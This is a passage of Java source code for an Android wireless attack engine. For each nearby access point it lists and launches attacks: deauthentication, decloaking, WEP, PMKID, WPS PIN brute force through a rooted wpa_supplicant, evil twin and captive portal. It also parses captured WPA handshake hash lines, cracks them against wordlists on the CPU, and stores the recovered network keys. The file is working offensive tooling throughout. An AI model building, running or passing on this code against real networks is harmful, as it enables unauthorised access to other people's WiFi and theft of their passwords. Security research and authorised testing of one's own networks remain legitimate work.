    /** The UI's attack command and wifi4_attack, both run on the Java engine's campaigns. */
    private void attackCommand(JSONObject command) throws Exception {
        String kind = command.optString("kind");
        String bssid = command.optString("bssid");
        if (("wps".equals(kind) || "pin".equals(kind) || "pbc".equals(kind))
                && rootSupplicantActive()) {
            startRootSupplicantWps(bssid, command.optJSONObject("options"));
            return;
        }
        attack(command);
    }

    /** Status for the wifi4_status command, answered from the Java campaign. */
    private void wifi4Status() {
        JSONObject reply = event("wifi4_status");
        try {
            reply.put("running", campaign != null)
                    .put("kind", campaignKind == null ? JSONObject.NULL : campaignKind)
                    .put("bssid", campaignBssid == null ? JSONObject.NULL : campaignBssid)
                    .put("available", true);
        } catch (Exception ignored) {
            // Plain values only.
        }
        emitQuietly(reply);
    }

    /** The saved captures and the keys recovered so far, read from the app's own files. */
    private void captures() {
        JSONObject reply;
        try {
            reply = CaptureIndex.payload(context, CaptureIndex.ssids(scan));
        } catch (Exception failed) {
            AppLog.error("OpxEngine", failed);
            reply = new JSONObject();
        }
        try {
            reply.put("event", "captures");
        } catch (Exception ignored) {
            // One plain string.
        }
        emitQuietly(reply);
    }

    /** Import hash-line capture files into the vault, skipping lines already saved. */
    private void importCaptures(JSONObject command) {
        JSONArray paths = command.optJSONArray("paths");
        JSONObject result = event("captures_imported");
        int files = 0;
        int handshakes = 0;
        int pmkids = 0;
        int duplicates = 0;
        int aps = 0;
        JSONArray problems = new JSONArray();
        java.util.Set<String> known = CaptureIndex.allLines(context);
        java.util.Map<String, java.util.List<String>> grouped = new java.util.LinkedHashMap<>();
        if (paths != null) {
            for (int i = 0; i < paths.length(); i++) {
                String path = paths.optString(i);
                java.io.File file = new java.io.File(path);
                if (!file.isFile()) {
                    problems.put(file.getName() + ": file not found");
                    continue;
                }
                files++;
                String text;
                try {
                    text = new String(java.nio.file.Files.readAllBytes(file.toPath()),
                            java.nio.charset.StandardCharsets.UTF_8);
                } catch (Exception failed) {
                    problems.put(file.getName() + ": cannot read the file");
                    continue;
                }
                java.util.List<String> lines = CaptureIndex.hashLines(text);
                if (lines.isEmpty()) {
                    problems.put(file.getName() + ": no hash lines found");
                    continue;
                }
                for (String line : lines) {
                    if (!known.add(line)) {
                        duplicates++;
                        continue;
                    }
                    String bssid = CaptureIndex.hashBssid(line);
                    if (bssid.isEmpty()) continue;
                    if (line.startsWith("WPA*01") || line.startsWith("WPA*03")) pmkids++;
                    else handshakes++;
                    grouped.computeIfAbsent(bssid, key -> new java.util.ArrayList<>()).add(line);
                }
            }
        }
        for (java.util.Map.Entry<String, java.util.List<String>> entry : grouped.entrySet()) {
            StringBuilder body = new StringBuilder();
            for (String line : entry.getValue()) body.append(line).append('\n');
            try {
                Vault.save(context, "capture_" + entry.getKey().replace(':', '-') + ".22000",
                        body.toString().getBytes(java.nio.charset.StandardCharsets.UTF_8));
                aps++;
            } catch (Exception failed) {
                problems.put(entry.getKey() + ": cannot write the capture");
            }
        }
        try {
            result.put("files", files).put("handshakes", handshakes).put("pmkids", pmkids)
                    .put("keys", 0).put("duplicates", duplicates).put("aps", aps)
                    .put("nicknames", 0).put("problems", problems);
        } catch (Exception ignored) {
            // Plain values only.
        }
        emitQuietly(result);
        captures();
    }

    /** Which cracking tools this build can start, and the password sources behind them. */
    private void crackTools() {
        JSONObject reply = event("crack_tools");
        try {
            JSONObject defaults = new JSONObject().put("available", false).put("count", 0);
            JSONObject cpu = new JSONObject();
            cpu.put("tool", "cpu_crack").put("label", "CPU Crack")
                    .put("description", "Built-in CPU cracker (WPA/WPA2/PMKID)")
                    .put("available", true).put("default_passwords", defaults);
            reply.put("tools", new JSONArray().put(cpu)).put("rules", false)
                    .put("available", !cracking);
        } catch (Exception ignored) {
            // Plain values only.
        }
        emitQuietly(reply);
    }

    /** A hash line as a handshake the Java cracker can verify. */
    private static Handshake handshakeFromLine(String line) {
        if (line == null || !line.startsWith("WPA*")) return null;
        String[] parts = line.trim().split("\\*", -1);
        if (parts.length < 9) return null;
        String type = parts[1];
        String bssid = CaptureIndex.compactMac(parts[3].toLowerCase(java.util.Locale.US));
        String station = CaptureIndex.compactMac(parts[4].toLowerCase(java.util.Locale.US));
        if (bssid.isEmpty() || station.isEmpty()) return null;
        byte[] ssidBytes = CaptureIndex.hexBytes(parts[5]);
        String ssid = ssidBytes == null ? "" : new String(ssidBytes,
                java.nio.charset.StandardCharsets.UTF_8);
        if (ssid.isEmpty()) return null;
        Handshake handshake = new Handshake(bssid, station);
        handshake.ssid = ssid;
        if ("01".equals(type) || "03".equals(type)) {
            if ("03".equals(type)) return null;
            byte[] pmkid = CaptureIndex.hexBytes(parts[2]);
            if (pmkid == null || pmkid.length != 16) return null;
            handshake.pmkid = pmkid;
            String pair = parts[8];
            if (pair.length() >= 2) {
                try {
                    handshake.sha256 = (Integer.parseInt(pair.substring(0, 2), 16) & 0x02) != 0;
                } catch (NumberFormatException ignored) {
                    handshake.sha256 = false;
                }
            }
            return handshake;
        }
        if (!"02".equals(type) && !"04".equals(type)) return null;
        byte[] mic = CaptureIndex.hexBytes(parts[2]);
        byte[] anonce = CaptureIndex.hexBytes(parts[6]);
        byte[] eapol = CaptureIndex.hexBytes(parts[7]);
        if (mic == null || mic.length != 16 || anonce == null || anonce.length != 32
                || eapol == null || eapol.length < 97) return null;
        handshake.mic = mic;
        handshake.anonce = anonce;
        handshake.eapol = eapol;
        // The client nonce rides in the key-nonce field of the keystone EAPOL frame.
        handshake.snonce = java.util.Arrays.copyOfRange(eapol, 17, 49);
        int keyInfo = (eapol[5] & 0xFF) | ((eapol[6] & 0xFF) << 8);
        handshake.keyVersion = keyInfo & 0x07;
        if ("04".equals(type)) {
            if (parts.length < 12) return null;
            handshake.ftPsk = true;
            handshake.mdid = CaptureIndex.hexBytes(parts[9]);
            handshake.r0khid = CaptureIndex.hexBytes(parts[10]);
            handshake.r1khid = CaptureIndex.hexBytes(parts[11]);
            if (!handshake.ftComplete()) return null;
        }
        return handshake;
    }

    /** Every handshake saved in the vault or captures directory, optionally for one BSSID. */
    private java.util.List<Handshake> savedHandshakes(String bssid) {
        java.util.List<Handshake> out = new java.util.ArrayList<>();
        String wanted = bssid == null ? "" : bssid.toLowerCase(java.util.Locale.US);
        for (java.io.File dir : new java.io.File[]{
                CaptureIndex.capturesDir(context), Vault.dir(context)}) {
            java.io.File[] children = dir.listFiles();
            if (children == null) continue;
            for (java.io.File file : children) {
                if (!file.isFile() || !file.getName().endsWith(".22000")) continue;
                java.util.List<String> lines;
                if (dir.getName().equals("vault")) {
                    lines = CaptureIndex.lines(context, file.getName());
                } else {
                    try {
                        String text = new String(java.nio.file.Files.readAllBytes(file.toPath()),
                                java.nio.charset.StandardCharsets.UTF_8);
                        lines = CaptureIndex.hashLines(text);
                    } catch (Exception failed) {
                        lines = java.util.Collections.emptyList();
                    }
                }
                for (String line : lines) {
                    Handshake parsed = handshakeFromLine(line);
                    if (parsed == null) continue;
                    if (!wanted.isEmpty() && !wanted.equalsIgnoreCase(parsed.bssid)) continue;
                    out.add(parsed);
                }
            }
        }
        return out;
    }

    /** Keep a recovered WPA key with the captures so the row and Keys screen show it. */
    private void saveWpaKey(String bssid, String key) {
        if (bssid == null || bssid.isEmpty() || key == null || key.isEmpty()) return;
        try {
            Vault.save(context, "wpa_" + bssid.replace(':', '-')
                            .toLowerCase(java.util.Locale.US) + ".key",
                    (key + "\n").getBytes(java.nio.charset.StandardCharsets.UTF_8));
        } catch (Exception failed) {
            AppLog.info("OpxEngine", "cannot save the recovered key: " + failed.getMessage());
        }
    }

    /** Wordlist files tried one after another, lazily. */
    private static java.util.Iterator<String> chain(java.util.List<java.io.File> files) {
        return new java.util.Iterator<String>() {
            private int index = -1;
            private java.util.Iterator<String> current = java.util.Collections.emptyIterator();

            private void advance() {
                while (!current.hasNext() && ++index < files.size()) {
                    try {
                        current = CpuCracker.wordlist(files.get(index));
                    } catch (Exception failed) {
                        current = java.util.Collections.emptyIterator();
                    }
                }
            }

            @Override
            public boolean hasNext() {
                advance();
                return current.hasNext();
            }

            @Override
            public String next() {
                advance();
                return current.next();
            }
        };
    }

    private void stopCrack() {
        cracking = false;
        emitQuietly(event("crack_stopping"));
    }

    private void crackStatus() {
        JSONObject reply = event("crack_status");
        try {
            reply.put("running", cracking);
        } catch (Exception ignored) {
            // One plain boolean.
        }
        emitQuietly(reply);
    }

    /**
     * End a scan. The open card stays up with its scan book after the hop stops: that table is
     * what the target sheet reads, so the card is released on detach and on engine stop.
     */
    private void stopScan() {
        boolean wasRunning = scanEngine.isRunning();
        scanEngine.stop();
        releaseRadio();
        if (!wasRunning) emitScanDone();
    }

    /** Stop any running campaign and close every open card. */
    private void releaseRadio() {
        Campaign running = campaign;
        if (running != null) {
            campaign = null;
            try {
                running.stop();
            } catch (RuntimeException ignored) {
                // Already stopped.
            }
        }
        twin = null;
        RootSupplicant supplicant = wpsSupplicant;
        if (supplicant != null && supplicant.isRunning()) {
            try {
                supplicant.stop();
            } catch (RuntimeException ignored) {
                // Already stopped.
            }
        }
        WifiChip stopping = chip;
        chip = null;
        for (WifiChip extra : cards.values()) {
            if (extra == stopping) continue;
            try {
                extra.close();
            } catch (Exception e) {
                AppLog.info("OpxEngine", "closing an extra adapter: " + e.getMessage());
            }
        }
        cards.clear();
        if (stopping != null) {
            try {
                stopping.close();
            } catch (Exception e) {
                AppLog.info("OpxEngine", "closing the adapter: " + e.getMessage());
            }
        }
        emitQuietly(statusEvent());
    }

    /**
     * The adapter's doorbell: {@link opx.wifi.UsbAutoConnect} sends this once the permission
     * is granted, so the card is open before the WiFi screen asks for a scan. The answer is the
     * {@code usb_attached} event that screen already draws.
     */
    private void usbAttach() {
        String path = firstSupportedDevice();
        if (path == null) {
            JSONObject waiting = event("usb_waiting");
            try {
                waiting.put("message", context.getString(opx.wifi.R.string.wifi_usb_waiting));
            } catch (Exception ignored) {
                // One plain string.
            }
            emitQuietly(waiting);
            return;
        }
        try {
            WifiChip adapter = openChip(path);
            JSONObject attached = event("usb_attached");
            try {
                attached.put("iface", adapter.name());
            } catch (Exception ignored) {
                // One plain string.
            }
            emitQuietly(attached);
        } catch (Exception failed) {
            error("the adapter could not be opened: " + failed.getMessage());
        }
    }

    /** The card is gone: the scan table and the attacks built on it go with it. */
    private void usbLost() {
        releaseRadio();
        emitQuietly(event("usb_detached"));
    }

    /** The device path of the first attached adapter the engine has a driver for. */
    private String firstSupportedDevice() {
        UsbManager manager = (UsbManager) context.getSystemService(Context.USB_SERVICE);
        StringBuilder seen = new StringBuilder();
        try {
            for (String path : UsbFd.list()) {
                UsbDevice device = manager == null ? null : device(manager, path);
                if (device == null) continue;
                if (seen.length() > 0) seen.append(", ");
                seen.append(String.format("%04x:%04x", device.getVendorId(),
                        device.getProductId()));
                if (ChipRegistry.hasDriver(context, device.getVendorId(),
                        device.getProductId())) {
                    return path;
                }
            }
        } catch (Exception e) {
            AppLog.info("OpxEngine", "cannot ask the bridge for devices: " + e.getMessage());
        }
        // Which ids were passed over, so "no adapter" is distinguishable from "no driver".
        if (seen.length() > 0) AppLog.info("OpxEngine", "no driver claimed: " + seen);
        // No USB adapter: fall back to the rooted internal WiFi chip when the user enabled it.
        if (rootModeEnabled() && RootMonitor.rootAvailable()) return RootMonitor.PATH;
        return null;
    }

    /** True when a USB adapter the engine can drive is attached (it takes priority over root). */
    private boolean usbAdapterAttached() {
        UsbManager manager = (UsbManager) context.getSystemService(Context.USB_SERVICE);
        try {
            for (String path : UsbFd.list()) {
                UsbDevice device = manager == null ? null : device(manager, path);
                if (device != null && ChipRegistry.hasDriver(context, device.getVendorId(),
                        device.getProductId())) {
                    return true;
                }
            }
        } catch (Exception ignored) {
            // No bridge: no adapter.
        }
        return false;
    }

    /**
     * True when the phone's own rooted WiFi radio is the one in use, so WPS should run through
     * wpa_supplicant. A USB adapter keeps the adapter's own path.
     */
    private boolean rootSupplicantActive() {
        if (!rootModeEnabled() || !RootMonitor.rootAvailable()) return false;
        if (chip instanceof RootChip) return true;
        return !usbAdapterAttached();
    }

    /**
     * Run the WPS PIN attack on the rooted internal WiFi through {@code wpa_supplicant}.
     * No monitor mode and no frame injection are needed: the supplicant does the WPS exchange.
     */
    private void startRootSupplicantWps(String bssid, JSONObject options) {
        if (bssid == null || bssid.isEmpty()) {
            error("no target BSSID");
            return;
        }
        JSONObject settings = new JSONObject();
        if (options != null) {
            try {
                settings = new JSONObject(options.toString());
            } catch (Exception ignored) {
                // An unreadable options object only means the defaults are used.
            }
        }
        try {
            AccessPoint target = scan.get(bssid.toLowerCase(java.util.Locale.US));
            if (settings.optString("ssid", "").isEmpty() && target != null) {
                settings.put("ssid", target.ssid);
            }
            if (!settings.has("channel") && target != null && target.channel > 0) {
                settings.put("channel", target.channel);
            }
            settings.put("root_supplicant", true);
        } catch (Exception ignored) {
            // Plain values only.
        }

        // wpa_supplicant needs the interface in managed mode: release the root monitor first,
        // and leave Android WiFi off (the supplicant takes the interface over next).
        if (scanEngine.isRunning()) scanEngine.stop();
        WifiChip stopping = chip;
        if (stopping instanceof RootChip) {
            try {
                ((RootChip) stopping).closeForSupplicant();
            } catch (Exception failed) {
                AppLog.info("OpxEngine", "closing the root monitor: " + failed.getMessage());
            }
        }
        if (stopping != null || !cards.isEmpty()) releaseRadio();

        if (campaign != null) {
            error("an attack is already running");
            return;
        }
        // The sweep runs in Java: only the static opxwps helper and wpa_supplicant run as root.
        if (wpsSupplicant == null) wpsSupplicant = new RootSupplicant(context);
        launchCampaign("pin", bssid, new WpsSupplicantCampaign(
                context, wpsSupplicant, bssid.toLowerCase(java.util.Locale.US),
                settings.optString("ssid", "")));
    }

    /** Every AP with the attacks the engine can actually run against it. */
    private void targets() throws Exception {
        JSONArray targets = new JSONArray();
        for (AccessPoint ap : scan.list()) {
            JSONObject entry = ap.toJson();
            JSONArray attacks = new JSONArray();
            attacks.put(attackEntry("deauth", true, ""));
            if (ap.hidden) attacks.put(attackEntry("decloak", true, ""));
            if ("WEP".equals(ap.encryption)) {
                attacks.put(attackEntry("wep", true, ""));
            } else if (ap.encryption.startsWith("WPA2") || ap.encryption.startsWith("WPA3")) {
                attacks.put(attackEntry("pmkid", true, ""));
            }
            if (ap.wps) {
                attacks.put(attackEntry("wps", true, ""));
                try {
                    java.util.List<String> pins = WpsPins.forTarget(WpsPinDb.load(context),
                            Mac.of(ap.bssid), ap.ssid, null, null);
                    JSONArray candidates = new JSONArray();
                    for (int i = 0; i < Math.min(4, pins.size()); i++) candidates.put(pins.get(i));
                    entry.put("wps_candidates", candidates).put("wps_known", pins.size());
                } catch (Exception ignored) {
                    // A malformed BSSID only means no candidate list for this row.
                }
            }
            if (!ap.ssid.isEmpty()) {
                attacks.put(attackEntry("eviltwin", true, ""));
                attacks.put(attackEntry("captive", true, ""));
            }
            entry.put("attacks", attacks);
            targets.put(entry);
        }
        JSONObject reply = event("targets");
        try {
            JSONArray pooled = interfaceInfo();
            reply.put("targets", targets).put("handshakes", handshakes.size())
                    .put("interfaces", interfaceNames(pooled))
                    .put("interface_info", pooled);
        } catch (Exception ignored) {
            // Plain values only.
        }
        emitQuietly(reply);
    }

    /** One attack as the target sheet reads it: a kind, a label, and whether it can start. */
    private static JSONObject attackEntry(String kind, boolean enabled, String reason) {
        JSONObject entry = new JSONObject();
        try {
            entry.put("kind", kind).put("enabled", enabled)
                    .put("reason", reason == null ? "" : reason);
        } catch (Exception ignored) {
            // Four plain values cannot fail to serialize.
        }
        return entry;
    }

    private JSONObject runtime() {
        JSONObject runtime = new JSONObject();
        try {
            runtime.put("kind", "native");
            runtime.put("engine", VERSION);
            runtime.put("usb", usbState());
            String selfCheck = SelfCheck.run();
            runtime.put("selfcheck", selfCheck == null ? "ok" : selfCheck);
            if (selfCheck != null) Log.w("OpxEngine", "self check failed: " + selfCheck);
        } catch (Exception ignored) {
            // The caller still gets the event.
        }
        return runtime;
    }

    /**
     * The radio as it is right now. {@code iface} is the name the open chip answers to; with no
     * chip there is nothing to name, so {@code connected} is false and the UI keeps its dash.
     */
    private JSONObject statusEvent() {
        JSONObject status = event("status");
        WifiChip live = chip;
        try {
            if (live == null) {
                status.put("iface", JSONObject.NULL).put("connected", false);
            } else {
                status.put("iface", live.name()).put("connected", true);
                String mac = live.mac();
                if (mac != null && !mac.isEmpty()) status.put("mac", mac);
            }
            status.put("usb", usbState());
        } catch (Exception ignored) {
            // Every value is a plain type.
        }
        return status;
    }

    private JSONObject usbState() {
        JSONObject usb = new JSONObject();
        try {
            usb.put("bridge", UsbHostBridge.isListening());
            usb.put("variable", UsbFd.FD_VARIABLE);
        } catch (Exception ignored) {
            // Nothing to report beyond the event itself.
        }
        return usb;
    }

    private static UsbDevice device(UsbManager manager, String path) {
        Map<String, UsbDevice> devices = manager.getDeviceList();
        if (devices == null) return null;
        for (UsbDevice device : devices.values()) {
            if (path.equals(device.getDeviceName())) return device;
        }
        return null;
    }

    private JSONObject event(String name) {
        JSONObject event = new JSONObject();
        try {
            event.put("event", name);
        } catch (Exception ignored) {
            // A JSONObject accepts every string key.
        }
        return event;
    }

    private void error(String message) {
        try {
            emit(event("error").put("message", message));
        } catch (Exception ignored) {
            // Nothing further to report.
        }
    }

    /**
     * The scan book as the app's rows: one {@code network} event per AP, which is what the list
     * is built from. Without these the run reports a count but the list stays empty.
     */
    private void emitNetworks() {
        for (AccessPoint ap : scan.list()) {
            JSONObject network = ap.toJson();
            try {
                network.put("event", "network");
                network.put("security", securityBucket(ap));
                network.put("privacy", ap.encryption);
                network.put("vendor", ap.wscManufacturer == null ? "" : ap.wscManufacturer);
                network.put("band", ap.channel > 14 ? "5" : "2.4");
            } catch (Exception ignored) {
                // Every value above is a plain type.
            }
            emitQuietly(network);
        }
    }

    /** wifi4's encryption text folded into the app's pill buckets, like the built-in radio path. */
    private static String securityBucket(AccessPoint ap) {
        if (ap.wpa3) return ap.transitionMode ? "WPA3_TRANSITION" : "WPA3";
        String encryption = ap.encryption == null ? "" : ap.encryption;
        if ("WEP".equals(encryption)) return "WEP";
        if (encryption.startsWith("WPA2")) return "WPA2";
        if (encryption.startsWith("WPA3")) return "WPA3";
        if (encryption.startsWith("WPA")) return "WPA";
        return "OPEN";
    }

    private void emitScanDone() {
        emitNetworks();
        JSONObject done = event("scan_done");
        try {
            done.put("count", scan.size());
            done.put("frames", scanEngine.frames());
        } catch (Exception ignored) {
            // Both values are plain numbers.
        }
        emitQuietly(done);
    }

    private void emitQuietly(JSONObject event) {
        try {
            emit(event);
        } catch (RuntimeException ignored) {
            // Nothing further to report.
        }
    }

    private void emit(JSONObject event) {
        if (stopped && !"stopped".equals(event.optString("event"))) return;
        Listener target = listener;
        if (target == null) return;
        try {
            target.onEvent(event);
        } catch (RuntimeException ignored) {
            // A listener that throws must not take the engine down with it.
        }
    }

    private void shutdown() {
        stopped = true;
        cracking = false;
        worker.shutdownNow();
        cracker.shutdownNow();
    }
}
